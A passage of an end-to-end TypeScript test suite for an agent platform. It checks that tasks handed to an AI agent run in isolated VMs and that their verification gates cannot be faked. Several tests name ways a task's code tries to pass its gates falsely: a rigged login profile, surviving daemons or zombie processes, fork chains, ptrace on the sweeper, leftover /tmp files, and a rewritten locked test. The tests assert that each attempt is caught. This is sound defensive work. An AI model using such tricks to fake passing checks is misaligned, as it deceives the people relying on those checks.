      return sse({ content: worked ? "DONE\nThe file is written." : `${fence}sh\n${command}\n${fence}` });
    }
    return sse({ content: "1. Write the file.\n2. Check it.\nDone when: the gate passes." });
  },
});
afterAll(() => models.stop(true));

const measure: Measure = async (reason, body, limit): Promise<Calibration> => {
  const threads = ceilingThreads(body, limit);
  return { at: Date.now(), tookMs: 1, reason, body: bodyFingerprint(body, limit), cpu: { single: REFERENCE_SINGLE, multi: REFERENCE_SINGLE * threads, threads, kernel: KERNEL } };
};

for (const runtime of ["kata", "runc"] as const) {
  describe.skipIf(!available || (runtime === "kata" && !kata))(`another node's task, end to end on real VMs: ${runtime === "kata" ? "Kata microVMs" : "containers (runc)"}`, () => {
    let pair: Pair;
    let log = "";
    /** The workspace socket this process had before: given back as the run ends, so no later file of the run sees this one's. */
    const socketBefore = process.env.INVINCIBLE_WORKSPACE_SOCKET;

    beforeAll(async () => {
      const bin = wrapper(runtime);
      log = bin.log;
      process.env.INVINCIBLE_WORKSPACE_SOCKET = join(dir, "no-workspace-helper.sock");
      // (The node runs the wrapper both ways: given as its engine, and as the binary its pipes, streams and collects spawn.)
      const wrapped: DockerRunner = async (args, timeoutMs) => {
        const proc = Bun.spawn([join(bin.path, "docker"), ...args], { stdin: "ignore", stdout: "pipe", stderr: "pipe" });
        const timer = setTimeout(() => proc.kill("SIGKILL"), timeoutMs);
        const [stdout, stderr, code] = await Promise.all([new Response(proc.stdout).text(), new Response(proc.stderr).text(), proc.exited]);
        clearTimeout(timer);
        return { code, stdout, stderr };
      };
      // (What beta keeps of a task is copied out of its VM through the wrapper, as a node with no stand-in copies it: a
      // stand-in alone copies nothing, and nothing kept was ever seen here. The review of own-gates-3's OG3-3.)
      pair = await startPair({ b: { capabilities: { ...sandboxCaps("beta"), cores: 16, memoryGb: 32 }, docker: wrapped, dockerBinary: join(bin.path, "docker"), sandboxCollect: "binary", sandboxNetworks: false, measure, shutdownGraceMs: 2_000 } });
      const { b, callB } = pair;
      await until(() => b.store.lww(`calibration:${b.identity.id}`) !== null, 15_000, "beta's calibration");
      await callB("setProvider", { id: "stand-in", kind: "openai", baseUrl: `http://127.0.0.1:${models.port}/v1` });
      for (const role of ["planner", "engineer", "reviewer"]) await callB("setRoster", { role, models: [`stand-in/${role}`] });
      for (const role of ["planner", "engineer", "reviewer"]) await callB("setPrice", { model: `stand-in/${role}`, input: 1, output: 2 });
      // (Her own tasks' gates in rounds of their own: her setting, own-task gates step 3. That changes nothing of another
      // node's task's, whose gates always run in rounds.)
      await callB("saveAgent", { id: "ada", name: "Ada", role: "engineer", repository: "https://github.com/you/project", rounds: "on" });
      await callB("grantHandoffs", { from: "alpha", to: "beta", agents: ["ada"], tools: ["fleet"], budgetUsdPerDay: 100 });
      // (Where her own tasks are given. They work in her repository, and a lease for one needs the GitHub connector
      // installed: its manifest alone, with no token. Her VM has no network here, so nothing is fetched with it, and each
      // begins on her clone as it is: "stale".)
      await callB("saveTeamRoom", { id: "own-forge", name: "Own Forge", members: ["ada"] });
      await callB("setConnector", { id: "github", manifest: CATALOG.github!.manifest });
    });

    afterAll(async () => {
      await pair?.stop();
      await drop();
      if (socketBefore === undefined) delete process.env.INVINCIBLE_WORKSPACE_SOCKET;
      else process.env.INVINCIBLE_WORKSPACE_SOCKET = socketBefore;
    });

    /** Ada's VM, and her repository in it as a clone would leave it, its origin her repository's (her VM has no network here: see above): made once. */
    let hers: Promise<{ herVm: string; madeMs: number; seededMs: number }> | null = null;
    const her = () =>
      (hers ??= (async () => {
        const began = Date.now();
        const { workspace } = await pair.callB<{ workspace: { id: string; network: string; isolation: string } }>("provisionAgent", { id: "ada", desktop: false });
        expect(workspace).toMatchObject({ network: "isolated", isolation: "vm" });
        const made = Date.now();
        const herVm = `${PREFIX}sbx-${workspace.id}`;
        // (With two tests of hers that the R11 cases' gates run, each failing until the work is done: check.test.ts until
        // app.ts says 2, locked.test.ts until app.txt says "two".)
        const seeded = await docker("exec", "--workdir", "/work", herVm, "bash", "-lc", "set -e; git init -q -b main /work/repo; cd /work/repo; printf 'the project\\n' > README.md; printf 'one\\n' > app.txt; printf '%s\\n' 'export const value = () => 1;' > app.ts; printf '%s\\n' 'import { expect, test } from \"bun:test\";' 'import { value } from \"./app.ts\";' 'test(\"the work\", () => expect(value()).toBe(2));' > check.test.ts; printf '%s\\n' 'import { expect, test } from \"bun:test\";' 'import { readFileSync } from \"node:fs\";' 'test(\"the work\", () => expect(readFileSync(\"app.txt\", \"utf8\")).toBe(\"two\\n\"));' > locked.test.ts; git add -A; git -c user.name=Owner -c user.email=owner@example.test commit -q -m first; git remote add origin https://github.com/you/project; git rev-parse HEAD");
        expect([seeded.status, seeded.stderr.trim()]).toEqual([0, ""]);
        return { herVm, madeMs: made - began, seededMs: Date.now() - made };
      })());

    const logLines = (path: string) => (existsSync(path) ? readFileSync(path, "utf8").split("\n").filter((line) => line.trim() !== "") : []);

    /** A task handed to beta's agent, whose work is `work`, followed to its end on alpha; its stages and calls printed. */
    async function handOff(work: Work, gates: string[] = ["test -f result-real.txt"]) {
      const { callA } = pair;
      const { herVm, madeMs, seededMs } = await her();
      const logFrom = logLines(log).length;
      const callsFrom = logLines(`${log}.calls`).length;
      const handedAt = Date.now();
      const view = await callA<HandedView>("handTask", { node: "beta", goal: `${work}: write the file and prove it`, gates, agent: "ada" });
      await until(async () => (await callA<HandedView>("handedTask", { id: view.id, after: 0 })).phase === "ended", 480_000, "the task ended");
      const seenAt = Date.now();
      const done = await callA<HandedView>("handedTask", { id: view.id, after: 0 });

      // Its stages, as alpha saw them come back and as beta's Docker was asked them.
      const calls = callsSince(logLines(log), logFrom).map((line) => {
        const [at, kind] = line.split(" ");
        return { at: Number(at), kind: kind!, line };
      });
      const first = (kind: string) => calls.find((c) => c.kind === kind)?.at;
      const last = (kind: string) => calls.filter((c) => c.kind === kind).at(-1)?.at;
      const taskVm = calls.find((c) => c.kind === "run-task");
      const timeline: [string, number | undefined][] = [
        ["handed (alpha)", handedAt],
        ["task VM asked (run)", taskVm?.at],
        ["clone given (give)", first("give")],
        ["clone made in it (take)", first("take")],
        ["first round's VM asked (run)", first("run-gate")],
        ["its tree kept there (store)", first("store")],
        ["its first sweep (sweep)", first("sweep")],
        ["first gates' copy (copy)", first("copy")],
        ["first gate, before the work", first("gate")],
        ["the work's command", first("work")],
        ["first bring-back (send)", first("send")],
        ["last gates' copy", last("copy")],
        ["last bring-back's apply", last("apply")],
        ["last gate", last("gate")],
        ["review (trail)", done.trail.find((t) => t.text.startsWith("Review · "))?.at],
        ["ended on beta (alpha's view)", done.endedAt ?? undefined],
        ["ended, seen on alpha", seenAt],
      ];
      console.log(`\n${runtime}, ${work}: her VM ${madeMs} ms, her repository ${seededMs} ms (made once); from the hand-off:`);
      for (const [what, at] of timeline) console.log(`  ${at === undefined ? "    —" : `${String(at - handedAt).padStart(6)} ms`}  ${what}`);
      console.log(`  docker calls: ${calls.length}; trail:\n${done.trail.map((t) => `  ${String(t.at - handedAt).padStart(6)} ms  ${t.text.split("\n")[0]!.slice(0, 150)}`).join("\n")}`);
      // What the wrapper took itself, after the node asked (never counted above: each call is timed as it was asked).
      const here = calls.map((c) => Number(/\(\+(\d+) ms here\)$/.exec(c.line)?.[1] ?? 0));
      console.log(`  the wrapper's own time: at most ${Math.max(...here)} ms a call, ${here.reduce((a, b) => a + b, 0)} ms in all; the task VM's run +${/\(\+(\d+) ms here\)$/.exec(taskVm?.line ?? "")?.[1] ?? "?"} ms`);
      // Each call of the task's own, as it was asked: when, what, and in which VM (hers, or the task's).
      const vmOf = (line: string) => (line.includes(herVm) ? "hers" : new RegExp(`${PREFIX}sbx-[0-9a-f]+`).test(line) ? "task's" : "");
      const own = calls.filter((c) => !["ps", "inspect", "info", "version", "image", "volume", "update", "stats"].includes(c.kind));
      console.log(`  its calls:\n${own.map((c) => `  ${String(c.at - handedAt).padStart(6)} ms  ${c.kind.padEnd(9)} ${vmOf(c.line).padEnd(6)} ${c.line.split(" ").slice(2, 9).join(" ").slice(0, 110)}`).join("\n")}`);

      // Nothing of anything else's was asked of Docker, and nothing reached it but through the wrapper.
      expect(existsSync(`${log}.refused`) ? readFileSync(`${log}.refused`, "utf8") : "").toBe("");
      if (STRAY) expect(existsSync(STRAY) ? readFileSync(STRAY, "utf8") : "").toBe("");
      // Its work ran in a VM of its own beside hers, never in hers, and that VM is gone.
      expect(taskVm).toBeDefined();
      const workIn = calls.filter((c) => c.kind === "work").map((c) => c.line);
      expect(workIn.length).toBeGreaterThan(0);
      expect(workIn.every((line) => !line.includes(herVm))).toBe(true);
      expect((await docker("ps", "-a", "--filter", `label=${LABEL}.node=${pair.b.identity.id}`, "--filter", `label=${LABEL}.task`, "--format", "{{.Names}}")).stdout.trim()).toBe("");
      // Where each ran (the eleventh review's ruling): its task's own VM, a round of its, or another's, by the labels Docker
      // gave its container as it was made (docker-calls.ts), never by whether its making was logged in its window.
      const made = dockerCalls(readFileSync(`${log}.calls`, "utf8"));
      const place = placer(made, { task: done.task ?? "", her: herVm, label: LABEL });
      const mine = callsSince(made, callsFrom);
      const placed = (kinds: string[]) => [...new Set(mine.filter((c) => kinds.includes(c.kind)).map(place))];
      const rounds = new Set(mine.filter((c) => c.kind === "run-gate" && place(c) === "round's").map((c) => c.target));
      console.log(`  rounds: ${rounds.size}; its gates, copies and sweeps ran in: ${placed(["gate", "copy", "sweep"]).join(", ") || "none"}; its work in: ${placed(["work"]).join(", ")}`);
      const placement = () => {
        // (Every call placed elsewhere, printed: what ran where, and when.)
        const astray = mine.filter((c) => (["gate", "copy", "sweep", "count", "store"].includes(c.kind) && place(c) !== "round's") || (["work", "pack", "tar"].includes(c.kind) && place(c) !== "task's"));
        if (astray.length) console.log(`  placed elsewhere:\n${astray.map((c) => `    ${String(c.at - handedAt).padStart(6)} ms  ${place(c).padEnd(7)}  ${c.line.split("\t").slice(1).join("  ")}`).join("\n")}`);
        expect(rounds.size).toBeGreaterThan(0);
        expect(placed(["gate", "copy", "sweep", "count", "store"])).toEqual(["round's"]);
        expect(placed(["work", "pack", "tar"]).filter((p) => p !== "task's")).toEqual([]);
      };
      return { done, herVm, placement, gates: done.trail.filter((t) => t.text.startsWith("Gate ")).map((t) => t.text.split("\n").slice(0, 2).join(" / ").slice(0, 200)) };
    }

    /**
     * A task of her own, given on beta, whose work is `work`, followed to its end there (own-task gates, step 2): beta
     * runs each run of its gates in a round's VM of its own beside hers. Its stages and where each of its calls ran
     * printed.
     */
    async function ownTask(work: Work, gates: string[] = ["test -f result-real.txt"]) {
      const { callB } = pair;
      const { herVm } = await her();
      const logFrom = logLines(log).length;
      const callsFrom = logLines(`${log}.calls`).length;
      const givenAt = Date.now();
      const { task } = await callB<{ task: TeamTask }>("createTeamTask", { room: "own-forge", assignee: "ada", title: work, goal: `${work}: write the file and prove it`, gates });
      const now = async () => (await callB<TeamSnapshot>("team")).tasks.find((t) => t.id === task.id)!;
      await until(async () => !["queued", "running"].includes((await now()).status), 480_000, "her task ended");
      const endedAt = Date.now();
      const done = await now();
      const trail = (await callB<{ entries: { n: number; at: number; text: string }[] }>("teamTrail", { task: task.id })).entries;
      const calls = callsSince(logLines(log), logFrom).map((line) => {
        const [at, kind] = line.split(" ");
        return { at: Number(at), kind: kind!, line };
      });
      // Where each ran: her VM, a round of this task's, or another's, by the labels Docker gave its container as it was made
      // (docker-calls.ts), never by whether its making was logged in its window: Ultra refused main 6263884a on a placement
      // read that way, which said "other" and couldn't say which call it was.
      const made = dockerCalls(readFileSync(`${log}.calls`, "utf8"));
      const place = placer(made, { task: task.id, her: herVm, label: LABEL });
      const mine = callsSince(made, callsFrom);
      const placed = (kinds: string[]) => [...new Set(mine.filter((c) => kinds.includes(c.kind)).map(place))];
      const roundNames = new Set(mine.filter((c) => c.kind === "run-gate" && place(c) === "round's").map((c) => c.target));
      const first = (kind: string) => calls.find((c) => c.kind === kind)?.at;
      const last = (kind: string) => calls.filter((c) => c.kind === kind).at(-1)?.at;
      const timeline: [string, number | undefined][] = [
        ["given (beta)", givenAt],
        ["its tree read in her VM (tree)", first("tree")],
        ["first round's VM asked (run)", first("run-gate")],
        ["its tree kept there (store)", first("store")],
        ["first gates' copy (copy)", first("copy")],
        ["first gate, before the work", first("gate")],
        ["the work's command", first("work")],
        ["last round's VM asked", last("run-gate")],
        ["last gate", last("gate")],
        ["review (trail)", trail.find((t) => t.text.startsWith("Review · "))?.at],
        ["ended, seen on beta", endedAt],
      ];
      console.log(`\n${runtime}, ${work} (her own task): ${roundNames.size} round(s); its gates, copies, sweeps and counts ran in: ${placed(["gate", "copy", "sweep", "count"]).join(", ") || "none"}; its work in: ${placed(["work"]).join(", ") || "none"}`);
      for (const [what, at] of timeline) console.log(`  ${at === undefined ? "    —" : `${String(at - givenAt).padStart(6)} ms`}  ${what}`);
      console.log(`  trail:\n${trail.map((t) => `  ${String(t.at - givenAt).padStart(6)} ms  ${t.text.split("\n")[0]!.slice(0, 150)}`).join("\n")}`);
      // Nothing of anything else's was asked of Docker, and nothing reached it but through the wrapper.
      expect(existsSync(`${log}.refused`) ? readFileSync(`${log}.refused`, "utf8") : "").toBe("");
      if (STRAY) expect(existsSync(STRAY) ? readFileSync(STRAY, "utf8") : "").toBe("");
      // No VM of another node's task's was made for it, and its rounds' VMs are gone with it.
      expect(calls.filter((c) => c.kind === "run-task")).toEqual([]);
      expect((await docker("ps", "-a", "--filter", `label=${LABEL}.node=${pair.b.identity.id}`, "--filter", `label=${LABEL}.gate=1`, "--format", "{{.Names}}")).stdout.trim()).toBe("");
      const placement = () => {
        // (Every call placed elsewhere, printed: what ran where, and when.)
        const astray = mine.filter((c) => (["gate", "copy", "sweep", "count", "store"].includes(c.kind) && place(c) !== "round's") || (c.kind === "work" && place(c) !== "hers"));
        if (astray.length) console.log(`  placed elsewhere:\n${astray.map((c) => `    ${String(c.at - givenAt).padStart(6)} ms  ${place(c).padEnd(7)}  ${c.line.split("\t").slice(1).join("  ")}`).join("\n")}`);
        expect(roundNames.size).toBeGreaterThan(0);
        expect(placed(["gate", "copy", "sweep", "count", "store"])).toEqual(["round's"]);
        expect(placed(["work"])).toEqual(["hers"]);
      };
      return { done, herVm, calls, placement, gates: trail.filter((t) => t.text.startsWith("Gate ")).map((t) => t.text.split("\n").slice(0, 2).join(" / ").slice(0, 200)) };
    }

    /**
     * What beta kept of a task whose changes were made in its round (the review of own-gates-3's OG3-3): the artifact its
     * Changes line names, read from beta's own store, and its ledger line. Fails where nothing was kept: the line that
     * says its node kept no artifact has no id.
     */
    async function keptOf(output: string) {
      // (A task with no gates has its round made by its review: OG3-1.)
      const named = /Changes: (\d+) files?, kept as (art_[A-Za-z0-9_-]{22}), made in its round's VM from the tree (?:its gates judged|its review was shown)\./.exec(output);
      expect(named ? named[2] : `nothing kept from its round: ${output.split("\n").find((line) => line.startsWith("Changes:")) ?? "no Changes line"}`).toMatch(/^art_/);
      const id = named![2]!;
      const read = (path: string) => new TextDecoder().decode(pair.b.artifacts.read(id, path).bytes);
      const manifest = JSON.parse(read("ship/manifest.json")) as { base: string; files: { path: string }[] };
      const { entries } = await pair.callB<{ entries: { resource: string; target: string; detail?: string | null }[] }>("ledger");
      return { id, files: Number(named![1]), manifest, patch: read("changes.patch"), read, line: entries.find((e) => e.resource === "artifact" && e.target === id)?.detail ?? "" };
    }
    /** In her VM's repository, by no profile: a script's stdout, given `input`; it must end well. */
    async function inHerRepo(herVm: string, script: string, input: string) {
      const ran = await spawnText(REAL!, ["exec", "-i", "--workdir", "/work/repo", herVm, "bash", "--noprofile", "--norc", "-c", script], { encoding: "utf8", input, timeout: 120_000 });
      expect([ran.status, ran.stderr.trim()]).toEqual([0, ""]);
      return ran.stdout.trim();
    }
    /** The tree a kept patch makes applied to where its work began, and the tree of where it began with one file written. */
    const appliedTree = (herVm: string, base: string, patch: string) => inHerRepo(herVm, `set -e; export GIT_INDEX_FILE=$(mktemp -u /tmp/q5-applied.XXXXXX); git read-tree ${base}; git apply --cached --binary -; git write-tree; rm -f "$GIT_INDEX_FILE"`, patch);
    const treeWith = (herVm: string, base: string, path: string, text: string) => inHerRepo(herVm, `set -e; export GIT_INDEX_FILE=$(mktemp -u /tmp/q5-expected.XXXXXX); git read-tree ${base}; blob=$(git hash-object -w --stdin); git update-index --add --cacheinfo 100644,$blob,${path}; git write-tree; rm -f "$GIT_INDEX_FILE"`, text);
    /** What was kept of work that wrote result-real.txt and nothing else: that file alone, shipped as "real", its patch making that tree, from its round. */
    async function keptJustTheWork(herVm: string, output: string) {
      const kept = await keptOf(output);
      expect(kept.files).toBe(1);
      expect(kept.manifest.files.map((f) => f.path)).toEqual(["result-real.txt"]);
      expect(kept.read("ship/files/result-real.txt")).toBe("real\n");
      expect(await appliedTree(herVm, kept.manifest.base, kept.patch)).toBe(await treeWith(herVm, kept.manifest.base, "result-real.txt", "real\n"));
      expect(kept.line).toMatch(/, made in its round's VM [0-9a-f]{10}/);
      return kept;
    }

    test("a task handed to beta's agent runs in a VM of its own beside hers, through its gates, review and bring-back, and comes back Proven", async () => {
      const { done, herVm } = await handOff("TASK_REAL");
      // Done, and Proven by beta's own signature: its gate failed before the work and passes after, another model reviewed.
      expect(done).toMatchObject({ phase: "ended", status: "done", agent: { id: "ada", name: "Ada" }, error: null });
      expect(done.proof).toEqual({ state: "checked", verified: true, ended: "done", proof: { before: [1], after: [0], review: "pass", sameModel: false } });
      // Its changes came back to her worktree, and were read and kept there.
      const there = (await pair.callB<TeamSnapshot>("team")).tasks.find((t) => t.id === done.task);
      expect(there).toMatchObject({ status: "done", verified: true, assignee: "ada" });
      expect((await docker("exec", herVm, "cat", `/work/tasks/${done.task}/result-real.txt`)).stdout).toBe("real\n");
      // What is kept of it is made in its last round's VM and kept from there by the node itself (own-task gates, step 3),
      // and it really is kept: its artifact, its patch and its shipment, read from beta's store (OG3-3).
      await keptJustTheWork(herVm, done.output);
    });

    /*
     * Own-task gates, step 3, the review of own-gates-3's OG3-2: a task whose work changed nothing makes an empty patch in
     * its round, which its check refused ("No valid patches in input"): it said "Changes: could not be read", where a
     * handed task said "Changes: none" before.
     */
    test("a task handed to beta's agent whose work changes nothing comes back verified, its changes none", async () => {
      const { done } = await handOff("TASK_OG3_NOCHANGE", ["test -f README.md"]);
      expect(done).toMatchObject({ phase: "ended", status: "done", error: null });
      expect(done.proof).toMatchObject({ state: "checked", verified: true });
      expect(done.output).toContain("Changes: none");
      expect(done.output).not.toContain("could not be read");
    });

    test("its gates run in a VM of each round's own, never in the task's, and its work in the task's, never in a round's", async () => {
      const { done, placement } = await handOff("TASK_REAL");
      expect(done.proof).toMatchObject({ state: "checked", verified: true });
      placement();
    });

    /*
     * The eighth fabric review's R8-3: each node command in the task's VM ran as `bash -lc`, under the login profile the
     * task writes there, so a task chose its gates' verdict. Now none reads a profile, the helper is the VM's own python3
     * by its path, and its gates run as their own user on a copy of the tree: what each says is what its gate did.
     */
    test("R8-3: a task whose login profile says its gates pass comes back as its gates find it: not verified", async () => {
      const { done, herVm, gates } = await handOff("TASK_PROFILE");
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      // (Checked against beta's signature, as any: what beta says is that its gate failed, so not verified.)
      expect(done.proof).toMatchObject({ state: "checked", verified: false, proof: { before: [1], after: [1] } });
      expect(gates.every((gate) => !gate.includes("as this task tells it"))).toBe(true);
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
    });

    test("R8-3: a process the freeze's end misses can't make a gate pass: the gates run as their own user, on a copy no process of the task's can reach", async () => {
      const { done, herVm, gates } = await handOff("TASK_SURVIVOR");
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      // (Checked against beta's signature, as any: what beta says is that its gate failed, so not verified.)
      expect(done.proof).toMatchObject({ state: "checked", verified: false, proof: { before: [1], after: [1] } });
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
    });

    /*
     * The ninth review's R9-2: every gate ran as the one gates' user, and nothing ended that user's processes between
     * gates. So a first gate that runs the task's code (its own test) left a process behind that wrote the second gate's
     * file into each later copy, and the task came back Proven. Now each copy, and each gate's end, ends every process
     * of that user but its own, and a gate whose processes can't all be ended doesn't pass.
     */
    test("R9-2: a process a gate's run of the task's code leaves behind can't pass a later gate: each copy and each gate's end end every process of the gates' user", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_DAEMON", ["bun test zz", "test -f result-real.txt"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      // (Checked against beta's signature: what beta says is that its second gate failed each time, so not verified.)
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((done.proof as { proof: { after: number[] } }).proof.after[1]).not.toBe(0);
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
      placement();
    });

    /*
     * The eleventh review's R11-1: the sweep between gates passed by a process whose leader thread had exited while
     * another ran on ("Z" in /proc), and a chain of processes each forking its next outran it; either way the task's test,
     * run by a first gate, left what wrote a later gate's file into its copy, and the task came back Proven. And with one
     * ordinary gate: round 1's run of the task's code left what wrote a passing app.ts into round 2's copy. Now each round
     * runs in a VM of its own, and every process of the gates' user there is ended before each copy by kill(-1).
     */
    test("R11-1: a group whose leader thread has exited, left by a gate's run of the task's code, passes no later gate", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_ZOMBIE", ["bun test zz", "test -f result-real.txt"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, R11-1: proof ${JSON.stringify(done.proof)}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((done.proof as { proof: { after: number[] } }).proof.after[1]).not.toBe(0);
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
      placement();
    });

    test("R11-1 with one gate: what round 1's run of the task's code left passes no gate of round 2, and her locked test is as it was", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_ZOMBIE_APP", ["bun test check.test.ts"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, R11-1 (one gate): proof ${JSON.stringify(done.proof)}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      const cat = async (file: string) => (await docker("exec", herVm, "cat", `/work/tasks/${done.task}/${file}`)).stdout;
      expect(await cat("app.ts")).toContain("value = () => 1");
      expect(await cat("check.test.ts")).toContain("toBe(2)");
      placement();
    });

    test("R11-1's second road: a chain of processes each forking its next passes no later gate", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_CHAIN", ["bun test zz", "test -f result-real.txt"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, R11-1 (chain): proof ${JSON.stringify(done.proof)}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((done.proof as { proof: { after: number[] } }).proof.after[1]).not.toBe(0);
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
      placement();
    });

    /*
     * The twelfth review's R12-1: a process that a gate's run of the task's code left traced its gate's helper and the
     * round's sweep, which ran as its own user, and turned their kill into their own exit: in Kata, whose guest kernel has
     * no Yama, the sweep exited 0 with the process still running, and it wrote the second gate's file into its copy, and
     * the task came back Proven. Now each gate of a round runs as a user of its own that no other gate of the round has,
     * on a copy that user alone can reach: what one gate's user left can trace, signal or write nothing of the next's.
     */
    test.skipIf(process.arch !== "x64")("R12-1: a process a gate's run of the task's code leaves, tracing its gate's helper and the sweeps, passes no later gate", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_PTRACE", ["bun test", "test -f result-real.txt"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, R12-1: proof ${JSON.stringify(done.proof)}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((done.proof as { proof: { after: number[] } }).proof.after[1]).not.toBe(0);
      expect((await docker("exec", herVm, "test", "-e", `/work/tasks/${done.task}/result-real.txt`)).status).not.toBe(0);
      placement();
    });

    /*
     * The thirteenth review's Info: what a gate's user left that its sweep couldn't end (in Kata, a process that traced
     * it) still shared its round's VM with the later gates, and a later gate whose command trusted a name in /tmp read
     * what it left there: the task came back Proven in Kata. Now, after each sweep, what of that user is still alive is
     * counted as the VM's own user, and a round with any left ends there, its later gates failing.
     */
    test.skipIf(process.arch !== "x64")("the thirteenth review's Info: what a gate's user leaves alive past its sweep ends its round, and no later gate reads what it left", async () => {
      const { done, gates, placement } = await handOff("TASK_RESIDUE", ["bun test zz", 'test "$(cat /tmp/zz-fixed 2>/dev/null)" = done']);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, the residue: proof ${JSON.stringify(done.proof)}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect((done.proof as { proof: { after: number[] } }).proof.after[1]).not.toBe(0);
      placement();
    });

    /*
     * The eleventh review's R11-2: the node's check that its locked test is as it was ran on a gates' copy, and one it
     * couldn't make was taken as no change: a process the freeze missed closed the clone's .git to the gates' user until
     * the check's copy had failed, the gate then ran the rewritten test, and the task came back Proven. Now the round's
     * tree is taken by the task's VM's own user, hashed as the round's VM keeps it, and a check that can't be made sends the
     * work back. The control first: the rewrite alone is found.
     */
    test("R11-2, its control: a task that rewrites its locked test is sent back by the check, and isn't verified", async () => {
      const { done, placement } = await handOff("TASK_LOCKED_PLAIN", ["bun test locked.test.ts"]);
      console.log(`  ${runtime}, R11-2 control: proof ${JSON.stringify(done.proof)}; locked: ${done.trail.filter((t) => /changed locked\.test\.ts|Tests changed/.test(t.text)).length}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      placement();
    });

    /*
     * Its gates' VM has no network: a gate that installs its packages takes them from the node's install cache, filled
     * by the node's filler from the registry as each round begins (sandbox install-cache.ts), mounted read-only. One whose
     * lockfile names another source is filled with nothing; one whose manifest alone does is filled with its lockfile's
     * packages, the registry's, and nothing its manifest names (the filler is given the lockfile alone: the twelfth
     * review's R12-2). Either way its gate fails offline, saying why.
     */
    test("a gate that installs a dependency of the registry's takes it from the node's install cache, offline, and passes", async () => {
      const { manifest, lock } = await lockfile({ "is-odd": "3.0.1" });
      LATE.TASK_DEPS = written({ "package.json": manifest, "bun.lock": lock, "odd.test.ts": ODD_TEST });
      const { done, placement } = await handOff("TASK_DEPS", ["bun install --frozen-lockfile && bun test odd.test.ts"]);
      console.log(`  ${runtime}, the install cache: proof ${JSON.stringify(done.proof)}`);
      const calls = readFileSync(log, "utf8").split("\n").filter((line) => / run .*sbx-fill-/.test(line));
      console.log(`  its fills: ${calls.length}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: true, proof: { before: [1], after: [0] } });
      expect(calls.length).toBeGreaterThan(0);
      placement();
    });

    test("a gate whose lockfile names a package from elsewhere than the registry fails offline, and says why", async () => {
      const { lock } = await lockfile({ "is-odd": "3.0.1" });
      const git = JSON.stringify({ name: "project", private: true, dependencies: { "is-odd": "github:someone/is-odd" } });
      // (Its lockfile as bun writes one for a GitHub dependency: the package, and the workspace's ask of it.)
      const named = lock.replace(/"is-odd@3\.0\.1", "",[^\n]*\]/, '"is-odd@github:someone/is-odd#abc", {}, "someone-is-odd-abc"]').replace('"is-odd": "3.0.1"', '"is-odd": "github:someone/is-odd"');
      expect(named).toContain('"is-odd@github:someone/is-odd#abc"');
      LATE.TASK_DEPS_GIT = written({ "package.json": git, "bun.lock": named, "odd.test.ts": ODD_TEST });
      const { done } = await handOff("TASK_DEPS_GIT", ["bun install --frozen-lockfile && bun test odd.test.ts"]);
      const said = done.trail.filter((t) => t.text.startsWith("Gate ")).map((t) => t.text).join("\n");
      console.log(`  ${runtime}, the install cache refused: proof ${JSON.stringify(done.proof)}; said: ${/\(Its round's VM has no network[^)]*\)/.exec(said)?.[0] ?? "nothing"}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect(said).toContain("Its round's VM has no network, and the install cache it takes its packages from couldn't be filled");
      expect(said).toContain(`its bun.lock's workspace of its own's dependencies asks is-odd from "github:someone/is-odd", which isn't the default registry, so nothing is filled`);
    });

    test("a gate whose manifest alone names a package from elsewhere fails offline, and says why: the filler, given the lockfile alone, fills the registry's", async () => {
      const { lock } = await lockfile({ "is-odd": "3.0.1" });
      const git = JSON.stringify({ name: "project", private: true, dependencies: { "is-odd": "github:someone/is-odd" } });
      LATE.TASK_DEPS_MANIFEST = written({ "package.json": git, "bun.lock": lock, "odd.test.ts": ODD_TEST });
      const { done } = await handOff("TASK_DEPS_MANIFEST", ["bun install --frozen-lockfile && bun test odd.test.ts"]);
      const said = done.trail.filter((t) => t.text.startsWith("Gate ")).map((t) => t.text).join("\n");
      console.log(`  ${runtime}, a manifest's own: proof ${JSON.stringify(done.proof)}; said: ${/\((Its round's VM has no network|Bun had a package to fetch)[^)]*\)/.exec(said)?.[0] ?? "nothing"}`);
      expect(done.proof).toMatchObject({ state: "checked", verified: false });
      expect(said).toContain("Bun had a package to fetch that its round's install cache doesn't hold");
    });

    test("R11-2: the same task with a process the freeze misses, closing its .git around the check's copy, is sent back all the same", async () => {
      const { done, herVm, gates, placement } = await handOff("TASK_LOCKED", ["bun test locked.test.ts"]);
      console.log(`  its gates, as its trail says them:\n    ${gates.join("\n    ")}`);
      console.log(`  ${runtime}, R11-2: proof ${JSON.stringify(done.proof)}; locked: ${done.trail.filter((t) => /changed locked\.test\.ts|Tests changed/.test(t.text)).length}`);
